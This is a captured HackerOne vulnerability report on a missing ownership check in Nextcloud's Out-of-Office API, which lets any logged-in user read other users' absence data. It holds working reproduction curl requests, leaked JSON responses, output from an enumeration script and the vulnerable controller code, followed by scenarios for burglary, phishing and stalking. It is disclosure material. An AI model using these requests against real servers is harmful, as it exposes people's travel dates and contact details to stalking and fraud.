fetched 2026-12-10 from https://hackerone.com/reports/3382343

HackerOne #3382343, Nextcloud - BOLA/IDOR in the Out-of-Office API. Captured as text from the report page (the page is client-rendered; this is the
rendered summary and timeline). This capture supports the `IDOR-ADMIN` class file: a per-user subresource read by another authenticated user.

[1] Nextcloud | Report #3382343 - BOLA/IDOR in Out-of-Office API allows any authenticated user to read other users' absence data | HackerOne — hackerone.com
https://hackerone.com/reports/3382343

Nextcloud | Report #3382343 - BOLA/IDOR in Out-of-Office API allows any authenticated user to read other users' absence data | HackerOne

BOLA/IDOR in Out-of-Office API allows any authenticated user to read other users' absence data

Timeline 

cyberjoker

 submitted a report to Nextcloud.

October 13, 2025, 6:50pm UTC

## Summary

The Out-of-Office (OOO) API endpoints at `/ocs/v2.php/apps/dav/api/v1/outOfOffice/{userId}` and `/ocs/v2.php/apps/dav/api/v1/outOfOffice/{userId}/now` suffer from a Broken Object Level Authorization (BOLA) vulnerability. Any authenticated user can retrieve the out-of-office data of any other user by manipulating the `userId` path parameter, without any ownership validation.

The vulnerable endpoints are marked with `#[NoAdminRequired]`, meaning any logged-in user can access them. However, the controller (`OutOfOfficeController.php`) does not verify that the authenticated user is requesting their own data. This allows unauthorized access to sensitive personal information including:

- Vacation start and end dates
- Personal absence messages (which may contain phone numbers, travel destinations, health information)
- Replacement contact user IDs and display names
- Real-time absence status

This violates user privacy expectations and exposes sensitive data that could be used for social engineering, physical security threats (e.g., knowing when someone's home is empty), or corporate intelligence gathering.

## Steps To Reproduce

### Prerequisites

- Nextcloud server with version 32.0.0.13 (tested and confirmed vulnerable)
- Two user accounts: "bob" (attacker) and "alice" (victim)
- Alice has configured out-of-office data

### Reproduction Steps

Step 1: Create test environment

Set up a Nextcloud 32.0.0 instance with at least two users:

Code• 340 Bytes

1# Create users via OCC command 2 export OC_PASS= alice_password_123 3 docker exec -e OC_PASS -u www-data nextcloud-app php occ user:add --password-from-env --display-name="Alice Johnson" alice 4 5 export OC_PASS= bob_password_123 6 docker exec -e OC_PASS -u www-data nextcloud-app php occ user:add --password-from-env --display-name="Bob Attacker" bob

Step 2: Generate app passwords for testing

Code• 530 Bytes

1# Generate token for Alice (victim) 2 export NC_PASS= alice_password_123 3 docker exec -e NC_PASS -u www-data nextcloud-app php occ user:add-app-password alice --password-from-env 4 5# Output example: REDACTED-LAB-TOKEN 6 7# Generate token for Bob (attacker) 8 export NC_PASS= bob_password_123 9 docker exec -e NC_PASS -u www-data nextcloud-app php occ user:add-app-password bob --password-from-env 10 11# Output example: REDACTED-LAB-TOKEN

Step 3: Configure Alice's out-of-office data

Using Alice's token, set her out-of-office with sensitive information:

Code• 482 Bytes

1 curl -X POST "http://localhost:8088/ocs/v2.php/apps/dav/api/v1/outOfOffice/alice" \ 2 -H "Authorization: Bearer REDACTED-LAB-TOKEN" \ 3 -H "OCS-APIRequest: true" \ 4 -H "Content-Type: application/x-www-form-urlencoded" \ 5 -d "firstDay=2025-12-20" \ 6 -d "lastDay=2026-01-05" \ 7 -d "status=On vacation" \ 8 -d "message=Away on family vacation in Aspen. Cell: 1-555-0123." 9 10# Response: HTTP 200 OK - Data configured successfully

Step 4: Exploit the BOLA vulnerability

As user "bob", request alice's out-of-office data using Bob's token:

Code• 210 Bytes

1 curl -s "http://localhost:8088/ocs/v2.php/apps/dav/api/v1/outOfOffice/alice" \ 2 -H "Authorization: Bearer REDACTED-LAB-TOKEN" \ 3 -H "OCS-APIRequest: true"

Expected behavior (secure): HTTP 403 Forbidden - bob should not be able to access alice's data

Actual behavior (vulnerable): HTTP 200 OK with full OOO data:

Code• 404 Bytes

1{ 2 "ocs": { 3 "meta": { 4 "status": "ok", 5 "statuscode": 200, 6 "message": "OK" 7 }, 8 "data": { 9 "id": 1, 10 "userId": "alice", 11 "firstDay": "2025-12-20", 12 "lastDay": "2026-01-05", 13 "status": "On vacation", 14 "message": "Away on family vacation in Aspen. Cell: 1-555-0123.", 15 "replacementUserId": "", 16 "replacementUserDisplayName": "" 17 } 18 } 19}

VULNERABILITY CONFIRMED: Bob successfully accessed Alice's private out-of-office data including:

- Vacation dates (December 20, 2025 - January 5, 2026)
- Travel destination (Aspen)
- Personal phone number (1-555-0123)
- 17-day absence period

Step 5: Verify real-time status endpoint also vulnerable

Code• 214 Bytes

1 curl -s "http://localhost:8088/ocs/v2.php/apps/dav/api/v1/outOfOffice/alice/now" \ 2 -H "Authorization: Bearer REDACTED-LAB-TOKEN" \ 3 -H "OCS-APIRequest: true"

Returns alice's current absence status without authorization check.

Step 6: Mass enumeration demonstration

Automated Python script successfully enumerated multiple users:

Code• 685 Bytes

1# Using the provided exploit_bola.py script 2 uv run python exploit_bola.py 3 4# Output: 5# ============================================================ 6# Nextcloud Out-of-Office BOLA Exploit 7# ============================================================ 8# [*] Starting enumeration of 5 users... 9# [*] Checking: admin... ❌ No data 10# [*] Checking: alice... ✅ OUT OF OFFICE FOUND 11# First Day: 2025-12-20 12# Last Day: 2026-01-05 13# Message: Away on family vacation in Aspen. Cell: 1-555-0123. 14# [*] Checking: bob... ❌ No data 15# [*] Checking: charlie... ❌ No data 16# [*] Checking: dave... ❌ No data 17# 18# [+] Extracted OOO data for 1 users 19# [+] Results saved to: ooo_leak.json

Exported Data (ooo_leak.json):

Code• 280 Bytes

1{ 2 "alice": { 3 "id": 1, 4 "userId": "alice", 5 "firstDay": "2025-12-20", 6 "lastDay": "2026-01-05", 7 "status": "On vacation", 8 "message": "Away on family vacation in Aspen. Cell: 1-555-0123.", 9 "replacementUserId": "", 10 "replacementUserDisplayName": "" 11 } 12}

This demonstrates successful mass enumeration and data exfiltration capability.

## Supporting Material/References

### Code References

Vulnerable Controller: `apps/dav/lib/Controller/OutOfOfficeController.php`

Lines 79-100 (getOutOfOffice method):

Code• 1.05 KiB

1#[NoAdminRequired] 2#[ApiRoute(verb: 'GET', url: '/api/v1/outOfOffice/{userId}')] 3 public function getOutOfOffice(string $userId): DataResponse { 4 try { 5 // ⚠️ VULNERABILITY: No ownership validation 6 // Missing check: if ($this->userId !== $userId) { return new DataResponse([], Http::STATUS_FORBIDDEN); } 7 8 $data = $this-> absenceService-> getAbsence($userId); 9 10 if ($data === null) { 11 return new DataResponse([], Http:: STATUS_NOT_FOUND); 12 } 13 } catch (DoesNotExistException) { 14 return new DataResponse([], Http:: STATUS_NOT_FOUND); 15 } 16 17 return new DataResponse([ 18 'id' => $data-> getId(), 19 'userId' => $data-> getUserId(), 20 'firstDay' => $data-> getFirstDay(), 21 'lastDay' => $data-> getLastDay(), 22 'status' => $data-> getStatus(), 23 'message' => $data-> getMessage(), // ⚠️ May contain sensitive personal information 24 'replacementUserId' => $data-> getReplacementUserId(), 25 'replacementUserDisplayName' => $data-> getReplacementUserDisplayName(), 26 ]); 27}

Lines 52-68 (getCurrentOutOfOfficeData method):

Code• 698 Bytes

1#[NoAdminRequired] 2#[ApiRoute(verb: 'GET', url: '/api/v1/outOfOffice/{userId}/now')] 3 public function getCurrentOutOfOfficeData(string $userId): DataResponse { 4 $user = $this-> userManager-> get($userId); 5 6 if ($user === null) { 7 return new DataResponse([], Http:: STATUS_NOT_FOUND); 8 } 9 10 try { 11 // ⚠️ VULNERABILITY: No ownership validation 12 $data = $this-> absenceService-> getCurrentAbsence($user); 13 14 if ($data === null) { 15 return new DataResponse([], Http:: STATUS_NOT_FOUND); 16 } 17 } catch (DoesNotExistException) { 18 return new DataResponse([], Http:: STATUS_NOT_FOUND); 19 } 20 21 return new DataResponse($data-> jsonSerialize()); 22}

Route Definitions: `apps/dav/appinfo/routes.php` (lines 12-18)

Comparison with Secure Endpoint:

For reference, the `setOutOfOffice` method (lines 117-168) correctly validates ownership:

Code• 495 Bytes

1#[NoAdminRequired] 2#[ApiRoute(verb: 'POST', url: '/api/v1/outOfOffice')] 3 public function setOutOfOffice(...): DataResponse { 4 // ✅ SECURE: Gets current user from session 5 $user = $this-> userSession?-> getUser(); 6 7 if ($user === null) { 8 return new DataResponse([], Http:: STATUS_UNAUTHORIZED); 9 } 10 11 // Only operates on authenticated user's own data 12 $data = $this-> absenceService-> createOrUpdateAbsence($user, ...); 13 return new DataResponse($data-> jsonSerialize()); 14}

The GET endpoints should follow the same pattern.

### Lab Environment

I have created and tested a complete Docker-based lab environment:

- Location: Attached `testing_lab_and_guides.zip`
- Platform: Tested on macOS (Apple Silicon) with Docker Desktop
- Nextcloud Version: 32.0.0.13 (confirmed vulnerable)
- Database: MariaDB 11.4
- Setup time: ~10 minutes
- Status: ✅ Vulnerability confirmed in live testing

## Impact

### Security Impact

An attacker with any authenticated user account can:

1. Enumerate all users' out-of-office data across the entire Nextcloud instance
2. Access sensitive personal information including:

- Exact vacation dates (when homes are empty)
- Personal contact information (phone numbers, alternate emails)
- Travel destinations and plans
- Medical or family emergency details
- Internal replacement contact chains
3. Monitor real-time absence status to know when specific users are currently unavailable

### Real-World Attack Scenarios

#### Scenario 1: Physical Security Threat (Home Burglary)

Likelihood: MEDIUM-HIGH

- Attacker is a disgruntled employee or external threat with compromised credentials
- Enumerates OOO data for executives and high-value employees
- Discovers: "CEO away Dec 24 - Jan 7, family vacation in Europe"
- Cross-references with public information (LinkedIn, company website) to identify home address
- Plans burglary during confirmed absence period
- Impact: Property theft, physical security breach

#### Scenario 2: Social Engineering Amplification

Likelihood: HIGH

- Attacker discovers: "Alice on maternity leave until March. Contact HR for urgent matters."
- Uses this context to call HR: "Hi, this is Alice's insurance provider. Need to verify her coverage for the baby..."
- OOO context provides legitimacy and reduces suspicion
- Impact: Identity theft, PII disclosure, insurance fraud

#### Scenario 3: Corporate Espionage

Likelihood: MEDIUM

- Competitor creates account via public registration (if enabled)
- Enumerates OOO for entire R&D department
- Discovers: "All engineers away Oct 15-20 - attending conference"
- Identifies the conference (probably TechCrunch Disrupt)
- Sends targeted phishing to replacement contacts about "urgent security patch"
- Impact: Intellectual property theft, data breach, competitive disadvantage

#### Scenario 4: Stalking / Harassment

Likelihood: MEDIUM

- Attacker has personal motivation to track victim
- Continuously monitors victim's OOO status
- Tracks travel patterns: "Every Friday afternoon - yoga retreat", "Vacation in Bali Nov 1-14"
- Uses information for physical stalking or harassment
- Impact: Personal safety threat, restraining order violations, psychological harm

#### Scenario 5: Insider Threat Intelligence

Likelihood: HIGH

- Low-privilege employee wants to understand organizational dynamics
- Enumerates management team's OOO patterns
- Identifies optimal times for unauthorized activities (when supervisors are absent)
- Maps internal escalation chains via replacement contact fields
- Impact: Internal security circumvention, privilege escalation planning

### Privacy & Compliance Impact

#### GDPR (European Union / EEA)

This vulnerability constitutes a personal data breach under GDPR Article 4(12) - unauthorized disclosure of personal data.

Article 32 - Security of Processing:

- Lack of proper authorization controls constitutes a failure to implement appropriate technical measures
- Organizations must notify supervisory authorities within 72 hours of becoming aware (Article 33)
- Subject to administrative fines under Article 83

Article 9 - Special Categories of Personal Data (Conditional):

- OOO messages may contain special-category data (health, family status)
- Examples: "Medical leave for surgery", "Maternity leave", "Family emergency"
- If special-category data is processed without proper safeguards, Article 83(5) penalties apply

Consequences:

- Breach notification to supervisory authority required
- Potential notification to affected data subjects
- Administrative fines (tiered based on infringement severity)
- Regulatory scrutiny and reputational damage

#### CCPA/CPRA (California)

Government Enforcement:

- Unauthorized disclosure of personal information without proper access controls
- California Attorney General or Privacy Protection Agency may seek civil penalties
- Per-violation fines (differentiated between unintentional and intentional violations)

Private Right of Action (Limited):

- Consumer lawsuits apply only for breaches of specific data elements defined in Cal. Civ. Code § 1798.81.5(d)
- Examples: login credentials, SSN, medical/health-insurance information
- Generic OOO data (vacation dates, phone numbers) typically does not trigger private right of action
- Organizations should assess whether exposed data meets statutory thresholds

#### HIPAA (Healthcare - Conditional)

Applicability:

- Applies only to HIPAA-covered entities (healthcare providers, plans) and business associates
- OOO messages become Protected Health Information (PHI) only when created/held by covered entities
- Many corporate Nextcloud deployments are not HIPAA-regulated

If Applicable:

- Examples of PHI in OOO: "Out for chemotherapy treatment", "Medical procedure recovery"
- Tiered civil monetary penalties (per violation, inflation-adjusted annually)
- Potential HHS Office for Civil Rights investigation
- Breach notification requirements under HITECH Act

### Business Impact

1. Workforce Availability Intelligence: Competitors can track key personnel availability
2. Executive Vulnerability Mapping: Identify high-value targets and their schedules
3. Internal Contact Chain Discovery: Map organizational structure via replacement users
4. Operational Security Failure: Enemies know when specific users are unavailable
5. Trust Violation: Users expect privacy in personal absence information

### Technical Impact Summary

| Impact Category | Severity | Description |
| --- | --- | --- |
| Confidentiality | HIGH | Complete disclosure of target user's OOO data |
| Integrity | None | No data modification through this vulnerability |
| Availability | None | No service disruption |
| Privacy | CRITICAL | Personal information, travel plans, contact details exposed |
| Compliance | HIGH | GDPR breach notification requirements, potential regulatory fines |
| Physical Security | MEDIUM | Home burglary intelligence via absence dates |

October 13, 2025, 6:50pm UTC

Informative

Severity

Medium (6.5)

Disclosed

April 14, 2026, 6:48pm UTC

Weakness

Insecure Direct Object Reference (IDOR)

CVE ID

Bounty

Retest

Total reward
